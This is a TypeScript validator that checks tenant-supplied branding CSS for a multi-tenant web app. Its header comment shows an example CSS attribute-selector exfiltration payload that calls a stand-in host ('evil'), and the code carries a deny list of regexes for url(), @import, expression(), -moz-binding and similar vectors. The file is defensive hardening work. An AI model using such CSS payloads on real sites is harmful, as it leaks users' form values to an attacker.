/**
 * Tenant white-label CSS is injected verbatim into a <style> for every user of
 * the tenant (client AppShell). textContent keeps it inside the element and the
 * CSP keeps scripts out, but CSS itself can exfiltrate: with img-src https:
 * allowed, `input[value^="a"]{background:url(https://evil/a)}` reads attribute
 * values one character at a time, and @import / -moz-binding / expression()
 * are the classic escalation vectors. The column was an unbounded text with a
 * plain z.string() — a 1 MB stylesheet served on every page load. A tenant
 * admin is the author, so this is tenant-admin → tenant-user hardening, not a
 * privilege boundary.
 */
import { BRAND_ATTRIBUTION_ATTR, BRAND_ATTRIBUTION_ID, BRAND_POWERED_BY } from "../shared/brand";

export const CUSTOM_CSS_MAX_BYTES = 65536;

const FORBIDDEN = [
  { re: /url\s*\(/i, why: "url() is not allowed (external resource loads / attribute exfiltration)" },
  // image-set() and src() take bare string URLs, and @font-face carries a src —
  // the same attribute-selector exfiltration url() enables, and img-src https:
  // in the CSP lets the fetch through.
  { re: /(?:-webkit-)?image-set\s*\(/i, why: "image-set() is not allowed (external resource loads / attribute exfiltration)" },
  { re: /\bsrc\s*\(/i, why: "src() is not allowed" },
  { re: /@font-face\b/i, why: "@font-face is not allowed" },
  { re: /@import\b/i, why: "@import is not allowed" },
  { re: /expression\s*\(/i, why: "expression() is not allowed" },
  { re: /-moz-binding\b/i, why: "-moz-binding is not allowed" },
  { re: /\bbehavior\s*:/i, why: "behavior: is not allowed" },
  { re: /<\/?\s*style\b/i, why: "style tags are not allowed" },
  { re: /javascript\s*:/i, why: "javascript: is not allowed" },
  // Catch-all, LAST: a bare external URL is refused even when it reaches the
  // stylesheet through a construct not named above. It is ordered last so the
  // specific rule is what the operator is told (an "@import" stays "@import",
  // not "external URLs"), which is what the refusal messages are pinned on.
  { re: /https?:\/\//i, why: "external URLs are not allowed in branding CSS" },
];

/** Comments and escaped characters can hide a token from a naive regex. */
function normalize(css: string): string {
  return css
    .replace(/\/\*[\s\S]*?\*\//g, "")           // strip comments
    .replace(/\\([0-9a-f]{1,6})\s?/gi, (_, h) => { // decode CSS hex escapes
      const cp = parseInt(h, 16); return cp > 0 && cp < 0x10ffff ? String.fromCodePoint(cp) : "";
    })
    .replace(/\\(.)/g, "$1");                         // and single-char escapes
}

/**
 * The "Powered by ExSIEM" mark every signed-in page carries (shared/brand.ts,
 * client/src/components/PoweredByExsiem.tsx). CSS that NAMES it — its id, its
 * data attribute, its data-testid, or an attribute selector reaching for its
 * accessible name or tooltip — is refused at save time with a message that says
 * so.
 *
 * This is the cheap FIRST layer, not the enforcement: CSS reaches an element by
 * structure (`nav > div:last-child`) as easily as by name, and hides it in more
 * ways than any list of selectors could name. The enforcement is in the browser
 * (client/src/lib/attributionGuard.ts), which measures whether the mark is
 * really visible with the tenant's CSS applied and removes the CSS when it is
 * not. This layer exists so the obvious attempt gets a clear 400 instead of a
 * save that silently does not apply.
 */
const NAMES_THE_MARK = [
  new RegExp(BRAND_ATTRIBUTION_ID, "i"),
  new RegExp(BRAND_ATTRIBUTION_ATTR, "i"),
  /data-exsiem/i,
  // [aria-label*="Powered"], [title^="ExSIEM"], [alt~="exsiem"] …
  /\[\s*(?:aria-label|title|alt|aria-roledescription)\b[^\]]*(?:powered|exsiem|stump)/i,
];

/** Returns a problem string when the stylesheet must be refused, else null. */
export function customCssProblem(css: unknown): string | null {
  if (css == null || css === "") return null;
  if (typeof css !== "string") return "customCss must be a string";
  if (Buffer.byteLength(css, "utf8") > CUSTOM_CSS_MAX_BYTES) return `customCss exceeds ${CUSTOM_CSS_MAX_BYTES} bytes`;
  const n = normalize(css);
  for (const f of FORBIDDEN) if (f.re.test(n)) return `customCss: ${f.why}`;
  if (NAMES_THE_MARK.some((re) => re.test(n))) {
    return `customCss: it targets the "${BRAND_POWERED_BY}" mark, which always stays. Custom CSS that hides or covers it is not applied.`;
  }
  return null;
}
